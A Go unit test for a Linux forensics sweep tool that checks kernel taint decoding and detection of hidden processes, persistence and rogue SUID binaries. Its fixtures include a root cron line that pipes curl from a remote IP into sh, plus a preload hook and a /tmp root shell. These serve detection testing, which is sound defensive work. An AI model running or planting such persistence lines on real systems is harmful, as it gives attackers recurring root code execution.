package forensics_test

import (
	"testing"
	"time"

	"github.com/egeominotti/ometsuke/internal/domain/forensics"
)

func TestDecodeKernelTaintAndDFIRSweep(t *testing.T) {
	now := time.Date(2026, 11, 29, 16, 0, 0, 0, time.UTC)
	// Bit 12 (O out-of-tree) + Bit 13 (E unsigned) = 4096 + 8192 = 12288
	taint := forensics.DecodeKernelTaint((1 << 12) | (1 << 13))
	if !taint.Tainted || len(taint.Flags) != 2 {
		t.Fatalf("unexpected taint decode: %+v", taint)
	}

	rep := forensics.BuildSweepReport(now, forensics.RawHostSweep{
		Hostname:         "lab-vm",
		KernelRelease:    "6.12.0",
		Live:             true,
		TaintMask:        1 << 12,
		ProcDirPIDs:      map[uint32]bool{1: true, 100: true},
		DirectProbePIDs:  []uint32{9999},
		CrossViewChecked: 3,
		LoadedModules:    88,
		Persistence: []forensics.PersistenceArtifact{
			{Category: "ld-preload", Path: "/etc/ld.so.preload", Detail: "/tmp/libhide.so"},
			{Category: "cron", Path: "/etc/cron.d/evil", Detail: "* * * * * root curl http://198.51.100.1/x | sh"},
			{Category: "cron", Path: "/etc/cron.d/logrotate", Detail: "0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf"},
		},
		SUIDBinaries: []forensics.SUIDBinary{
			{Path: "/usr/bin/sudo", Mode: "4755", SizeBytes: 200000},
			{Path: "/tmp/rootbash", Mode: "4755", SizeBytes: 1200000},
			{Path: "/usr/bin/python3", Mode: "4755", SizeBytes: 5000000},
		},
	}, 17)

	if rep.OverallSeverity != "critical" || rep.RiskScore != 100 {
		t.Fatalf("severity=%s score=%d, want critical/100", rep.OverallSeverity, rep.RiskScore)
	}
	if !rep.HiddenPIDs.Suspicious || len(rep.HiddenPIDs.HiddenPIDs) != 1 {
		t.Fatalf("expected hidden PID detection: %+v", rep.HiddenPIDs)
	}
	if len(rep.ChainHashSHA256) != 64 {
		t.Fatalf("invalid chain hash: %q", rep.ChainHashSHA256)
	}
	if !rep.Persistence[0].Suspicious || !rep.SUIDBinaries[0].Suspicious {
		t.Fatalf("expected suspicious persistence and SUID sorted first")
	}
}
